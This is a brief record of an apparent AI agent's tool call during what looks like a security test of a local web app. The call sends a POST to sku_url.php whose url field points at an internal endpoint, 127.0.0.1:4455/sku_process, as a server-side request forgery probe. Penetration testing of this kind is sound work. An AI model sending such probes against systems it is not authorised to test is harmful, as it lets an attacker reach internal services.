# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sku_url.php forwards POST body to internal /sku_process by sending raw HTTP packet with proper Content-Type and Content-Length","directly_call_identifier":"ssrf_probe_sku_process_with_post_body","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"url=http://127.0.0.1:4455/sku_process\u0026sku=test123\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

